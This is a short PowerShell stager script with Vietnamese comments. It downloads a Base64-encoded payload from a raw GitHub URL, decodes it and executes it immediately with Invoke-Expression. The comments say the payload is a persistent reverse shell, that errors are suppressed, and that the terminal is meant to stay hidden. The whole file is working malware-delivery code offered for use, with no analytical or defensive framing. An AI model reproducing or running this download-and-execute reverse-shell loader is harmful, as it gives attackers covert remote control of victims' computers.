# Thiết lập URL chứa Base64 payload (Base64 payload là nội dung của persistent_rshell.ps1)
# BẠN PHẢI THAY THẾ LINK NÀY BẰNG URL GITHUB RAW CỦA BẠN
$Url = "https://raw.githubusercontent.com/zh13uzz/tem/refs/heads/main/connect.txt"

# Tải nội dung Base64 từ URL
# Sử dụng Invoke-WebRequest để tải nội dung
try {
    $EncodedPayload = (Invoke-WebRequest -Uri $Url -UseBasicParsing -TimeoutSec 10).Content
    
    # Giải mã Base64 và thực thi payload ngay lập tức
    # Lệnh này sẽ giải mã và chạy script reverse shell.
    # Payload được Base64 với encoding UTF-16LE, nên chúng ta cần dùng phương pháp giải mã thích hợp.
    $DecodedScript = [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String($EncodedPayload))
    
    # Thực thi script đã giải mã.
    # Vì script reverse shell có vòng lặp vô hạn, nó sẽ tiếp tục chạy trong tiến trình hiện tại.
    Invoke-Expression $DecodedScript

} catch {
    # Bắt lỗi nếu không tải được file hoặc giải mã thất bại
    # Write-Host "Lỗi: Không thể tải hoặc thực thi payload. $_"
}

# CHÚ Ý: Sau khi Invoke-Expression chạy script có vòng lặp vô hạn, 
# tiến trình hiện tại sẽ bị kẹt lại trong vòng lặp reverse shell. 
# Để đảm bảo terminal bị ẩn, chúng ta cần phương thức gọi dưới đây.
